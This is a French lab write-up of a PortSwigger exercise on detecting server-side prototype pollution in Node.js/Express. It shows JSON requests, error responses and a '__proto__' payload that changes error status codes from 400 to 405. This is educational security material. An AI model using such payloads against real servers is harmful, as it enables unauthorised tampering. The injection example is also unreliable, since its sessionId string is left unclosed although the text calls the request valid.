---
icon: code-branch
---

# Détection sans reflet de propriétés modifiées

### Detecting server-side prototype pollution without polluted property reflection

{% embed url="https://portswigger.net/web-security/prototype-pollution/server-side/lab-detecting-server-side-prototype-pollution-without-polluted-property-reflection" %}

**Contexte du lab**

Ce lab tourne sur **Node.js** avec **Express**. Il est vulnérable à une **pollution de prototype côté serveur** car l’application **fusionne (merge) de manière non sûre** des données contrôlées par l’utilisateur dans un objet JavaScript côté serveur.

Objectif : **confirmer la vulnérabilité** en polluant `Object.prototype` de façon **visible mais non destructive**, uniquement via un changement de comportement du serveur (pas besoin d’exploiter plus loin).

Identifiants : `wiener:peter`.

<figure><img src="../../.gitbook/assets/{ABD0D453-AC28-4AFA-B3CB-4D0C7ED5DFFF}.png" alt=""><figcaption></figcaption></figure>

**Données envoyées par l’application (adresse)**

En modifiant _Billing_ / _Delivery address_, on observe que le navigateur envoie un JSON similaire à :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "P72CQIVn4eYngmsyw4efwGYTXt3RSMrU"
}
```

**Générer une erreur contrôlée pour observer la réponse**

Si on force une erreur de parsing JSON (par exemple en supprimant un guillemet), on obtient une réponse **400** et le serveur renvoie un objet d’erreur où le `body` contient notre payload (reflet) :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "P72CQIVn4eYngmsyw4efwGYTXt3RSMrU
}
```

Réponse typique :

```json
{
  "error": {
    "expose": true,
    "statusCode": 400,
    "status": 400,
    "body": "{\"address_line_1\":\"Wiener HQ\",\"address_line_2\":\"One Wiener Way\",\"city\":\"Wienerville\",\"postcode\":\"BU1 1RP\",\"country\":\"UK\",\"sessionId\":\"P72CQIVn4eYngmsyw4efwGYTXt3RSMrU\r\n}",
    "type": "entity.parse.failed"
  }
}
```

<figure><img src="../../.gitbook/assets/{CF101AA8-E666-445D-B493-7B4614A6DB72}.png" alt=""><figcaption></figcaption></figure>

**Idée : prouver la pollution sans “reflet” direct**

Plutôt que d’attendre de voir une propriété polluée renvoyée dans le body, on peut viser un **changement de comportement mesurable**, par exemple le **code HTTP** renvoyé lors d’une erreur.

Ici, le serveur utilise (ou propage) des champs comme `status` / `statusCode`. Si on arrive à polluer `Object.prototype.status`, alors lors des erreurs futures, Express (ou le handler d’erreur) peut récupérer cette valeur via l’héritage de prototype → le serveur renverra un **status différent**.

**Tentative de pollution via `__proto__`**

On injecte une clé `__proto__` dans le JSON (dans une requête “valide” côté JSON, pas une requête cassée), par exemple :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "P72CQIVn4eYngmsyw4efwGYTXt3RSMrU,
  "__proto__": {
    "status": 405
    }
}
```

<figure><img src="../../.gitbook/assets/{0E3ADAC1-446F-4697-8F06-447A7EF39BF0}.png" alt=""><figcaption></figcaption></figure>

Effet attendu : après cette pollution, **toute erreur** (par exemple une erreur de parsing JSON volontaire) peut désormais répondre avec **405 au lieu de 400**, car `status` est hérité depuis `Object.prototype`.

**Résultat / validation**

* Avant pollution : erreurs → `400`
* Après pollution : erreurs → `405` (ou autre code choisi)

<figure><img src="../../.gitbook/assets/{880D560F-8BA7-437B-AE97-36FDD182BA6C}.png" alt=""><figcaption></figcaption></figure>
